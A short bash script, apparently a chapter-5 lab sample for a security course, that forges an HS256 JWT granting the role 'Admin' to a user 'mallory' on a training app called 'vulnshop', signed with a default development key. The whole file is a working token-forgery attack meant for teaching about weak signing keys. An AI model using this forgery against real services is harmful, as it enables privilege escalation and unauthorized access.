#!/usr/bin/env bash
# Chapter 5: sign an admin token with the development key from the public repository.
# Usage: samples/ch05-crypto/forge-token.sh [key]   (prints the token)
set -euo pipefail
key=${1:-dev-only-signing-key-change-me-chapter-05-explains-why-0123456789}
b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }
header=$(printf '%s' '{"alg":"HS256","typ":"JWT"}' | b64url)
exp=$(( $(date +%s) + 3600 ))
payload=$(printf '{"sub":"999","name":"mallory","role":"Admin","iss":"https://vulnshop.local","aud":"vulnshop-api","exp":%s}' "$exp" | b64url)
signature=$(printf '%s' "$header.$payload" | openssl dgst -sha256 -hmac "$key" -binary | b64url)
echo "$header.$payload.$signature"
